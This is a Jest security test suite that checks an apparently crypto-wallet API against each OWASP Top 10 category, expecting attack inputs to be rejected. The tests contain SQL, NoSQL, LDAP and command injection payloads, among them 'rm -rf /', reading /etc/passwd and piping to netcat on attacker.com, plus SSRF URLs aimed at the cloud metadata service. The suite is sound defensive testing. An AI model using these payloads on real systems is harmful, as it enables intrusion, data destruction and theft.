import { describe, it, expect, beforeAll, afterAll } from '@jest/globals';
import axios from 'axios';
import { SecurityTestSuite } from '../../utils/security-test-suite';

describe('Security Tests - OWASP Top 10', () => {
  let securitySuite: SecurityTestSuite;
  let baseUrl: string;

  beforeAll(() => {
    securitySuite = new SecurityTestSuite();
    baseUrl = process.env.TEST_API_URL || 'http://localhost:3000';
  });

  afterAll(async () => {
    await securitySuite.cleanup();
  });

  describe('A01:2021 - Broken Access Control', () => {
    it('should prevent unauthorized access to other users accounts', async () => {
      // Create test user account
      const user1 = await securitySuite.createTestUser();
      const user2 = await securitySuite.createTestUser();

      // Get user1's token
      const user1Token = await securitySuite.authenticateUser(user1);

      // Attempt to access user2's account with user1's token
      const response = await axios.get(`${baseUrl}/api/accounts/${user2.id}`, {
        headers: { Authorization: `Bearer ${user1Token}` }
      });

      expect(response.status).toBe(403);
    });

    it('should prevent privilege escalation', async () => {
      const user = await securitySuite.createTestUser({ role: 'user' });
      const token = await securitySuite.authenticateUser(user);

      // Attempt to access admin endpoints
      const adminEndpoints = [
        '/api/admin/users',
        '/api/admin/system/health',
        '/api/admin/compliance/reports',
      ];

      for (const endpoint of adminEndpoints) {
        const response = await axios.get(`${baseUrl}${endpoint}`, {
          headers: { Authorization: `Bearer ${token}` }
        });

        expect(response.status).toBe(403);
      }
    });

    it('should enforce account ownership verification', async () => {
      const user1 = await securitySuite.createTestUser();
      const user2 = await securitySuite.createTestUser();

      const user1Token = await securitySuite.authenticateUser(user1);
      const wallet = await securitySuite.createWallet(user2.id);

      // Attempt to modify user2's wallet with user1's token
      const response = await axios.put(`${baseUrl}/api/wallets/${wallet.id}`, {
        label: 'Compromised Wallet'
      }, {
        headers: { Authorization: `Bearer ${user1Token}` }
      });

      expect(response.status).toBe(403);
    });
  });

  describe('A02:2021 - Cryptographic Failures', () => {
    it('should enforce HTTPS for all communications', async () => {
      if (process.env.NODE_ENV === 'production') {
        const httpUrl = baseUrl.replace('https://', 'http://');
        
        const response = await axios.get(`${httpUrl}/api/accounts/health`, {
          validateStatus: () => true
        });

        expect(response.status).toBe(301);
        expect(response.headers.location).toMatch(/^https:/);
      }
    });

    it('should reject weak encryption algorithms', async () => {
      // Test various weak encryption algorithms
      const weakAlgs = ['DES', 'RC4', 'MD5', 'SHA1'];
      
      for (const alg of weakAlgs) {
        const response = await axios.post(`${baseUrl}/api/encryption/validate`, {
          algorithm: alg,
          data: 'test-data'
        });

        expect(response.status).toBe(400);
        expect(response.data.error).toContain('Weak encryption algorithm');
      }
    });

    it('should require minimum key length', async () => {
      const response = await axios.post(`${baseUrl}/api/encryption/validate`, {
        algorithm: 'AES',
        keySize: 128 // Below minimum
      });

      expect(response.status).toBe(400);
      expect(response.data.error).toContain('Insufficient key length');
    });
  });

  describe('A03:2021 - Injection', () => {
    it('should prevent SQL injection', async () => {
      const maliciousInputs = [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "1' UNION SELECT * FROM users--",
        "admin'--",
      ];

      for (const input of maliciousInputs) {
        const response = await axios.get(`${baseUrl}/api/accounts/search`, {
          params: { query: input },
          validateStatus: () => true
        });

        // Should either reject or sanitize the input
        if (response.status === 200) {
          // Check that results don't contain unauthorized data
          expect(response.data.results).not.toContain('admin');
        }
      }
    });

    it('should prevent NoSQL injection', async () => {
      const maliciousPayloads = [
        { "$ne": null },
        { "$gt": "" },
        { "$where": "this.password" },
      ];

      for (const payload of maliciousPayloads) {
        const response = await axios.post(`${baseUrl}/api/accounts/query`, payload, {
          validateStatus: () => true
        });

        expect(response.status).toBe(400);
        expect(response.data.error).toContain('Invalid query format');
      }
    });

    it('should prevent LDAP injection', async () => {
      const ldapInjectionPayloads = [
        "*)(uid=*",
        "admin)(&(password=*",
        "*)(|(password=*))",
      ];

      for (const payload of ldapInjectionPayloads) {
        const response = await axios.post(`${baseUrl}/api/auth/ldap`, {
          username: payload,
          password: "test123"
        }, {
          validateStatus: () => true
        });

        expect(response.status).toBe(400);
      }
    });

    it('should prevent command injection', async () => {
      const commandPayloads = [
        "test; cat /etc/passwd",
        "test && rm -rf /",
        "test | nc attacker.com 4444",
        "test`whoami`",
      ];

      for (const payload of commandPayloads) {
        const response = await axios.post(`${baseUrl}/api/system/execute`, {
          command: payload
        }, {
          validateStatus: () => true
        });

        expect(response.status).toBe(400);
        expect(response.data.error).toContain('Command injection');
      }
    });
  });

  describe('A04:2021 - Insecure Design', () => {
    it('should implement rate limiting', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      // Send many requests quickly
      const requests = Array(200).fill(null).map(() =>
        axios.get(`${baseUrl}/api/accounts/health`, {
          headers: { Authorization: `Bearer ${token}` }
        })
      );

      const responses = await Promise.all(requests);
      const rateLimited = responses.filter(r => r.status === 429);

      expect(rateLimited.length).toBeGreaterThan(0);
    });

    it('should implement account lockout', async () => {
      const user = await securitySuite.createTestUser();
      const wrongPassword = 'wrongpassword';

      // Attempt multiple failed logins
      const loginPromises = Array(10).fill(null).map(() =>
        axios.post(`${baseUrl}/api/auth/login`, {
          email: user.email,
          password: wrongPassword
        }, { validateStatus: () => true })
      );

      const responses = await Promise.all(loginPromises);
      const lockedResponses = responses.filter(r => 
        r.status === 423 || r.data.error?.includes('locked')
      );

      expect(lockedResponses.length).toBeGreaterThan(0);
    });

    it('should implement transaction limits', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      const wallet = await securitySuite.createWallet(user.id);

      // Attempt large transactions
      const largeAmount = '1000000'; // 1 million
      const response = await axios.post(`${baseUrl}/api/transactions`, {
        from: wallet.address,
        to: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa',
        amount: largeAmount,
        currency: 'BTC'
      }, {
        headers: { Authorization: `Bearer ${token}` },
        validateStatus: () => true
      });

      expect(response.status).toBe(400);
      expect(response.data.error).toContain('Transaction limit exceeded');
    });
  });

  describe('A05:2021 - Security Misconfiguration', () => {
    it('should not expose sensitive information in headers', async () => {
      const response = await axios.get(`${baseUrl}/api/accounts/health`, {
        validateStatus: () => false
      });

      const sensitiveHeaders = [
        'server',
        'x-powered-by',
        'x-aspnet-version',
        'x-umbraco-version'
      ];

      sensitiveHeaders.forEach(header => {
        expect(response.headers[header]).toBeUndefined();
      });
    });

    it('should not expose stack traces in production', async () => {
      const response = await axios.post(`${baseUrl}/api/accounts/invalid`, {
        test: 'data'
      }, {
        validateStatus: () => true
      });

      if (process.env.NODE_ENV === 'production') {
        expect(response.data.stack).toBeUndefined();
        expect(response.data.trace).toBeUndefined();
      }
    });

    it('should implement secure HTTP headers', async () => {
      const response = await axios.get(`${baseUrl}/api/accounts/health`, {
        validateStatus: () => false
      });

      const securityHeaders = [
        'x-frame-options',
        'x-content-type-options',
        'x-xss-protection',
        'strict-transport-security',
        'content-security-policy'
      ];

      securityHeaders.forEach(header => {
        expect(response.headers[header]).toBeDefined();
      });
    });
  });

  describe('A06:2021 - Vulnerable and Outdated Components', () => {
    it('should not expose version information', async () => {
      const response = await axios.get(`${baseUrl}/api/accounts/health`, {
        validateStatus: () => false
      });

      const versionHeaders = ['server', 'x-powered-by'];
      versionHeaders.forEach(header => {
        expect(response.headers[header]).toBeUndefined();
      });
    });

    it('should reject known vulnerable request methods', async () => {
      const dangerousMethods = ['TRACE', 'TRACK', 'DEBUG'];

      for (const method of dangerousMethods) {
        const response = await axios({
          method: method as any,
          url: `${baseUrl}/api/accounts/health`,
          validateStatus: () => true
        });

        expect([400, 405]).toContain(response.status);
      }
    });
  });

  describe('A07:2021 - Identification and Authentication Failures', () => {
    it('should enforce strong password policy', async () => {
      const weakPasswords = [
        '123456',
        'password',
        'abc123',
        'qwerty',
        'password123'
      ];

      for (const password of weakPasswords) {
        const response = await axios.post(`${baseUrl}/api/auth/register`, {
          email: 'test@example.com',
          password: password,
          confirmPassword: password
        }, {
          validateStatus: () => true
        });

        expect(response.status).toBe(400);
        expect(response.data.error).toContain('Weak password');
      }
    });

    it('should implement session timeout', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      // Wait for session to expire
      await securitySuite.waitForSessionExpiration();

      const response = await axios.get(`${baseUrl}/api/accounts/profile`, {
        headers: { Authorization: `Bearer ${token}` }
      });

      expect(response.status).toBe(401);
    });

    it('should prevent token reuse after logout', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      // Logout
      await axios.post(`${baseUrl}/api/auth/logout`, {}, {
        headers: { Authorization: `Bearer ${token}` }
      });

      // Attempt to use token after logout
      const response = await axios.get(`${baseUrl}/api/accounts/profile`, {
        headers: { Authorization: `Bearer ${token}` }
      });

      expect(response.status).toBe(401);
    });
  });

  describe('A08:2021 - Software and Data Integrity Failures', () => {
    it('should validate data integrity in transactions', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      const wallet = await securitySuite.createWallet(user.id);

      // Attempt to modify transaction data
      const response = await axios.post(`${baseUrl}/api/transactions`, {
        from: wallet.address,
        to: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa',
        amount: '0.1',
        currency: 'BTC',
        // Attempt to add unauthorized field
        unauthorizedField: 'malicious-data'
      }, {
        headers: { Authorization: `Bearer ${token}` },
        validateStatus: () => true
      });

      expect(response.status).toBe(400);
      expect(response.data.error).toContain('Invalid field');
    });

    it('should verify digital signatures', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      const wallet = await securitySuite.createWallet(user.id);

      // Transaction with invalid signature
      const response = await axios.post(`${baseUrl}/api/transactions/sign`, {
        transactionId: 'test-tx',
        signature: 'invalid-signature'
      }, {
        headers: { Authorization: `Bearer ${token}` },
        validateStatus: () => true
      });

      expect(response.status).toBe(400);
    });
  });

  describe('A09:2021 - Security Logging and Monitoring Failures', () => {
    it('should log security events', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      // Trigger security event
      await axios.get(`${baseUrl}/api/admin/sensitive-data`, {
        headers: { Authorization: `Bearer ${token}` },
        validateStatus: () => true
      });

      // Verify event was logged
      const logs = await securitySuite.getSecurityLogs();
      expect(logs).toContainEqual(expect.objectContaining({
        eventType: 'unauthorized_access_attempt',
        userId: user.id
      }));
    });

    it('should monitor suspicious activities', async () => {
      const user = await securitySuite.createTestUser();
      const token = await securitySuite.authenticateUser(user);

      // Trigger multiple suspicious activities
      for (let i = 0; i < 5; i++) {
        await axios.get(`${baseUrl}/api/accounts/999999`, {
          headers: { Authorization: `Bearer ${token}` },
          validateStatus: () => true
        });
      }

      const alerts = await securitySuite.getSecurityAlerts();
      expect(alerts).toContainEqual(expect.objectContaining({
        alertType: 'suspicious_activity',
        userId: user.id
      }));
    });
  });

  describe('A10:2021 - Server-Side Request Forgery (SSRF)', () => {
    it('should prevent SSRF attacks', async () => {
      const maliciousUrls = [
        'http://169.254.169.254/latest/meta-data/',
        'http://localhost:22',
        'http://127.0.0.1:6379',
        'file:///etc/passwd'
      ];

      for (const url of maliciousUrls) {
        const response = await axios.post(`${baseUrl}/api/external/fetch`, {
          url: url
        }, {
          validateStatus: () => true
        });

        expect(response.status).toBe(400);
        expect(response.data.error).toContain('Blocked URL');
      }
    });

    it('should validate URLs before making requests', async () => {
      const response = await axios.post(`${baseUrl}/api/external/fetch`, {
        url: 'http://malicious-site.com/payload'
      }, {
        validateStatus: () => true
      });

      expect(response.status).toBe(400);
    });
  });
});
